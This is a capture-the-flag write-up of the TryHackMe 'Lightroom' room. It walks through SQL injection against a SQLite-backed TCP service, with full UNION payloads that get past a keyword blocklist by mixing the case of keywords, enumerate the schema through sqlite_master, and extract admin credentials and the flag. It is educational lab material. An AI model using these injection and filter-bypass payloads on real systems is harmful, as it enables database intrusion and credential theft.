# Lightroom — TryHackMe Writeup

**Target:** `10.130.153.136`
**Room:** [tryhackme.com/room/lightroom](https://tryhackme.com/room/lightroom)
**Category:** SQL Injection (SQLite, keyword-filtered)

---

## Recon

Initial scan showed two open ports:

- `22` — SSH
- `1337` — custom TCP service

Connecting to port 1337 with `nc` presents a banner:

```
Welcome to the Light database!
Please enter your username:
```

The prompt only asks for a username — no separate password field. Submitting a known-real username (`smokey`, given as a hint) returns a password directly:

```
Please enter your username: smokey
Password: vYQ5ngPpw8AdUmL
```

Submitting an unknown value instead returns `Username not found.` — a strong signal that whatever is typed gets dropped straight into a backend query, and the "username" field is really just doing a lookup: `password WHERE username = <input>`.

## Confirming the Injection

Submitting a single `'` breaks the query and leaks its structure via the error:

```
Please enter your username: '
Error: unrecognized token: "''' LIMIT 30"
```

This confirms the backend is building something like:

```sql
SELECT password FROM <table> WHERE username = '<input>' LIMIT 30
```

## Bypassing the Keyword Filter

Attempting a `UNION SELECT` in full caps triggers a filter:

```
Ahh there is a word in there I don't like :(
```

The filter blocks (at minimum) `SELECT`, `FROM`, `WHERE`, `TABLE`, and the comment sequences `/*`, `--`, `%0b`. Since SQL keywords aren't case-sensitive to the parser but this filter checks literal strings, mutating the case of each blocked word bypasses it cleanly:

```
UnIoN SeLeCt FrOm WHeRe
```

## Balancing the Quotes

A payload like `' UnIoN SeLeCt 1` still errors, because the app appends its own trailing `'` and `LIMIT 30` after the input — with only one quote supplied, that trailing `'` opens a new, unterminated string literal that swallows `LIMIT 30`:

```
Please enter your username: ' UnIoN SeLeCt 1
Error: unrecognized token: "' LIMIT 30"
```

Since `--` and `/*` are filtered, the fix is to make the payload's own trailing content pair up with the app's closing `'` instead of fighting it. Appending a tautology closes things out cleanly:

```
Please enter your username: ' UnIoN SeLeCt 1 WHeRe '1'='1
Password: 1
```

Injection confirmed — `UNION SELECT 1` executed and returned the literal `1` in the password position.

## Enumerating the Schema

SQLite exposes its schema through the built-in `sqlite_master` table — no need for the filtered word `TABLE`:

```
Please enter your username: ' UnIoN SeLeCt GROUP_CONCAT(name) FrOm sqlite_master WHeRe '1'='1
Password: usertable,admintable
```

Pulling the `sql` column from `sqlite_master` returns the literal `CREATE TABLE` statement, revealing column names:

```
Please enter your username: ' UnIoN SeLeCt sql FrOm sqlite_master WHeRe name='admintable' AnD '1'='1
Password: CREATE TABLE admintable (
                   id INTEGER PRIMARY KEY,
                   username TEXT,
                   password INTEGER)
```

`usertable` shares the identical schema (`id`, `username`, `password`).

## Extracting Admin Credentials

```
Please enter your username: ' UnIoN SeLeCt username FrOm admintable WHeRe '1'='1
Password: TryHackMeAdmin

Please enter your username: ' UnIoN SeLeCt password FrOm admintable WHeRe username='TryHackMeAdmin
Password: mamZtAuMlrsEy5bp6q17
```

These creds did **not** work over SSH — confirming they're application/database-level, not OS-level.

## Finding the Flag Row

`admintable` isn't limited to a single admin account. Pulling every username with `GROUP_CONCAT` (rather than filtering to one) revealed a second row:

```
Please enter your username: ' UnIoN SeLeCt GROUP_CONCAT(username) FrOm admintable WHeRe '1'='1
Password: TryHackMeAdmin,flag
```

A row with `username = 'flag'` — its `password` value is the room flag:

```
Please enter your username: ' UnIoN SeLeCt password FrOm admintable WHeRe username='flag
Password: <FLAG_HERE>
```

---

## Summary

| Step | Technique |
|---|---|
| Confirm injection | Single `'` breakout, read structure from error |
| Bypass keyword filter | Case-mutation of blocked SQL keywords |
| Fix trailing syntax error | Quote-balancing tautology (`WHeRe '1'='1`) instead of comments |
| Enumerate tables | `sqlite_master` (avoids literal word `TABLE`) |
| Enumerate columns | `sql` column in `sqlite_master` (full `CREATE TABLE` text) |
| Find the flag | Don't assume one row per table — `GROUP_CONCAT` to reveal *all* rows |

**Key takeaway:** blocklist-based filters that check literal keyword strings are trivially bypassed with case mutation, since SQL itself is case-insensitive for keywords. And when a UNION-based extraction returns a plausible-but-wrong value, check whether the target table actually has more than one row before assuming you're done.
